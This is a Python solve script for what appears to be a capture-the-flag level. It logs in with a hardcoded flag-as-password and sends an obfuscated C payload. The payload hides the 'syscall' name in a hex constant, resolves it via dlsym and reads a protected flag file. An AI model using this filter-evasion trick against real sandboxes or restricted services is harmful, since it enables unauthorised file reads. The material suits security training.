#!/usr/bin/env python3
from probe_chain import FLAG_RE, run_payload

USER = "level4"
PASSWORD = "FLAG-BE79t326XS03122r5A4206tv395P64WB"
PORT = 10257


def payload(level, nonce):
    base = f"/home/level{level}/aaaaatxtAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    return f'''char*strdup();long dlsym();char*p=strdup("{base}");*(long*)(p+22)=0x006c6c6163797373;long(*c)()=dlsym(0,p+22);*(int*)(p+13)=0x67616c66;*(p+17)=46;*(p+21)=0;long f=c(2,p,0),n=c(0,f,p,63);c(1,1,p,n);'''


def main():
    out = run_payload(USER, PASSWORD, PORT, payload(4, "NONCE-CJ6-L4-DLSYM-A"), wait=2.0)
    print(out)
    print("FLAGS", FLAG_RE.findall(out))


if __name__ == "__main__":
    main()
